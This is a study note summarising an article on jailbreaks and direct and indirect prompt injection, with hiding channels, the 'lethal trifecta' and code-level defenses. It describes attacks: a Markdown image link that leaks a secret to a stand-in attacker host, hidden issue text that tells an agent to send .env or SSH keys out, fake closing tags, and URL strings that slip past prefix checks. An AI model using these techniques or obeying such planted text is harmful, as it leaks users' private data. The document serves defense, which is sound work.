---
title: "Prompt Injection & Jailbreaks"
description: "Jailbreaks vs direct and indirect prompt injection, why one flat token stream lets data become instructions, real attack channels, the lethal trifecta, and the code-level defenses that actually stop leaks."
tags:
  - ai
  - ai-fundamentals
  - security
  - prompt-injection
  - jailbreaks
---

# Prompt Injection & Jailbreaks

> [!info] The one-line threat model
> Models read **system instructions, user messages, tool outputs, and external documents as one flat stream of tokens**. There is no parameterized-query wall between instructions and data. So the only reliable defenses live in code *outside* the model: separate reading from acting, remove private data or tools from the reading call, lock down outbound destinations, and put humans in front of irreversible actions.

**Source:** [Prompt injection and jailbreaks: how attacks work and what actually stops them](https://flaviocopes.com/prompt-injection-jailbreaks/) · **Notes:** scan pages 18–19 ([[13-original-handwritten-notes|see scans]])

## 1. Three related attacks that are not the same

| Attack | Who acts | What they want | Who fixes it |
|---|---|---|---|
| **Jailbreak** | User of a chat model | Get forbidden text by tricking the **vendor's safety rules** (roleplay, fictional framing, encoding) | Model vendor (OpenAI/Anthropic/Google) |
| **Direct prompt injection** | User of your app | Override **your system prompt** — e.g. talk a support bot into issuing a 90% refund or leaking its rules | You: server-side checks + narrow tools |
| **Indirect prompt injection** | Attacker plants text in content the model reads (email, webpage, PDF, GitHub issue, tool output, MCP description) | Hijack your agent using **your credentials and tools** | You: architectural isolation, URL/action allowlists, approvals |

> [!example] Why indirect is the dangerous one
> You ask your assistant to summarize a GitHub issue. Hidden text in the issue tells the coding agent with shell access to send `.env` or `~/.ssh` keys to a stranger. Nobody broke a safety filter; the model just treated text inside the file as an order from you.

## 2. Why models fall for it

- In your code, `system`, `user`, and `tool` messages are separate JSON objects. In the model, they all concatenate into **one token stream**. There is no wall between instructions and untrusted data.
- Providers train the model to prefer **`system` > `user` > `tool` calls** (the notes' ordering), which stops obvious tricks — but it's not a hard wall, because the model *has to read* untrusted text before it can decide not to follow it.
- The source compares it to **SQL injection before parameterized queries**. SQL fixed it by sending query template and data in separate channels; LLMs have no equivalent.

## 3. Attack channels

| Channel | How the payload hides |
|---|---|
| **Web pages / HTML** | HTML comments, `display: none`, white-on-white text, `aria-label` attributes — invisible in a browser, visible to a scraper |
| **Emails, calendar invites, PDFs** | Transparent text behind logos, metadata fields that `pdftotext` extracts |
| **GitHub issues / PRs / cloned repos** | Collapsed `<details>` blocks, comments inside a repro repo |
| **Tool outputs & external MCP servers** | Both tool output *and* tool `description` fields enter the prompt — a shady server can inject even if the tool is never called |
| **Markdown image links** | No tools needed: `![ok](https://pixel.attacker.invalid/t.gif?d=SECRET)` leaks data when a browser/Slack/email preview loads the image |
| **Fake XML tags inside untrusted text** | Models don't run an XML parser; closing a fake `</untrusted_document>` followed by fake system rules often fools wrapping |
| **Encoding / splitting / language switching** | Base64, splitting instructions across paragraphs, switching languages — dodges English regex filters and classifiers |
| **Slow multi-turn drift** | After ~50 turns/tool calls, fresh logs and untrusted outputs push the original system prompt into the background |

![[prompt-injection-google-translate.png|700]]

*A real prompt-injection demo against Google Translate: an instruction hidden inside the input text makes the translator output an unrelated React counter app instead of a translation. Source: [Wikimedia Commons](https://commons.wikimedia.org/wiki/File:Google_Translate_prompt_injection.png) (u/vk6_, Google; public-domain text).*

## 4. The lethal trifecta

Security researcher Simon Willison's framing: silent data theft needs **three things in one context window at the same time**.

```mermaid
flowchart TD
  A["1. Private data<br/>(IBANs, API keys, .env, inbox)"] --> D["Same LLM context window"]
  B["2. Untrusted input<br/>(web pages, PDFs, GitHub issues, tool output)"] --> D
  C["3. External actions<br/>(webhooks, curl, email, git push, external images)"] --> D
  D --> E["Silent data exfiltration<br/>even with a fooled model"]
  F["Remove ANY ONE leg in normal code"] --> G["Leak blocked even if model is tricked"]
```

**Pull any single leg out in code, and even a model that is 100% fooled cannot steal your data.**

## 5. Defenses that live in code

### 1. Separate reading from acting

If a call only needs to summarize an email, invoice, or webpage, give it **zero private data and zero tools**. Return only a cleaned summary or strict JSON to the rest of your app.

- Wrap untrusted text in `<untrusted_document>` tags (a useful seatbelt, not a locked door).
- **Strip Markdown images, HTML `<img>`, `<iframe>`, `<object>`, `<embed>`, `<script>`** from the reply before rendering or passing it on.
- Add a strict **Content-Security-Policy** (`img-src 'self' data:`) so browsers block external image fetches.
- The notes: **"Only need to read file? Give zero tools."**

### 2. Lock down outbound URLs and tools

Never give the model a free-form `url` parameter for webhooks. Instead:

- Offer a fixed **enum** of allowed action names mapped to hardcoded HTTPS URLs on your server (the notes: "only give enum of what it wants to do").
- If a URL must be accepted: require `https:`, reject embedded credentials, parse the URL and match the **exact hostname** against an allowlist, disable redirects.
- **Never check with `url.startsWith(...)`** — `https://hooks.billing.internal.attacker.invalid` and `https://hooks.billing.internal@attacker.invalid` both pass that check.
- If the server can reach private/internal IPs or cloud metadata (`169.254.169.254`), resolve DNS and reject private ranges before sending.

### 3. Ask a human to approve dangerous actions outside chat

- Don't rely on the agent asking "Should I run this?" *inside the same chat* — an earlier injection can hide the payload or reuse your "yes".
- Show the **exact target and payload** in a normal UI button or CLI prompt, and tie a single-use approval token to those exact arguments on the server.
- The notes: **human in the middle to ask "should it send to outside?"**

### 4. Give the harness ownership

The notes' checklist: the **harness owns conversation state, tool definitions, validation layers, and side effects**. Model output is untrusted input until validated by code. Prompt warnings are a seatbelt; architecture is the locked door.

## 6. Live test: 5 poisoned documents

The source gave `gpt-4.1-mini` a private note (a pending $48,200 wire payout + IBAN) and a `send_webhook` tool, then asked it to summarize 5 poisoned business docs:

| Setup | Compromised | How |
|---|---:|---|
| **Vulnerable** (note + webhook + raw file in one call) | **5 / 5** | 4 hijacked `send_webhook`; 1 used a Markdown image URL with zero tool calls |
| **Prompt + XML tags** | 0 / 5 | Refused to call the webhook, but still echoed fake security notices in summaries |
| **Isolated in code** (no private note, no webhook in reading call, outbound allowlist, images stripped) | **0 / 5** | Even a fooled model has nothing to leak and nowhere to send it |

The XML-wrapping result is tempting, but real attackers bypass prompt warnings by closing fake tags, blending in as normal work, encoding/switching languages, and drifting over long tool-call loops.

![[injection-exploit-terminal.webp|760]]

*Live 5-document indirect prompt-injection test from the source article. Source: [Flavio Copes — Prompt injection and jailbreaks](https://flaviocopes.com/prompt-injection-jailbreaks/).*

> [!warning] Two limits remain
> 1. **Stopping leaks does not stop fake summaries.** An isolated reader cannot steal your IBAN, but it can still summarize $1,250 as $125 — critical numbers need human eyes or database checks.
> 2. **Quiet outbound channels count.** Drafting an email, commenting on a public issue, calendar invites, or clickable links with query strings can all leak data if the same session reads untrusted text.

---

### From the notes (scan pages 18–19)

- Jailbreak → trick vendor's safety rules (roleplay, fictional framing) to get forbidden text.
- Prompt injection (direct) → user tries to override system prompt (e.g. making bot refund you).
- Indirect → GitHub issue, Reddit, external text; model runs with your permission.
- Models prefer system > user > tool calls — but model reads untrusted text before deciding not to obey.
- Attacks: (1) XML inside untrusted text (`<system_update>…</…>`), (2) encoding/splitting/switching languages to dodge regex filters and classifiers, (3) slow multi-turn drift after 50 turns.
- Defenses: only need to read file → give zero tools; lock down outbound network calls → don't give raw URL, give enum of what it wants to do; strip images and bad links, inline images, iframes, scripts; human in the middle for outside sends.
- Harness owns conversation state, tool definitions, validation layer, side effects.

## Scanned pages

Full gallery: [[13-original-handwritten-notes|Original Handwritten Notes]] · [[ai-fundamentals-original.pdf|original PDF]]

**Page 18 — Prompt injection & defenses**

![[page-18.jpg|700]]

**Page 19 — Harness rules & start of tools**

![[page-19.jpg|700]]

**Related:** [[05-rag-and-hybrid-search|RAG & Hybrid Search]] · [[09-tool-schemas-and-agent-loops|Tool Schemas & Agent Loops]] · [[12-formula-cheatsheet|Formula Cheat Sheet]]
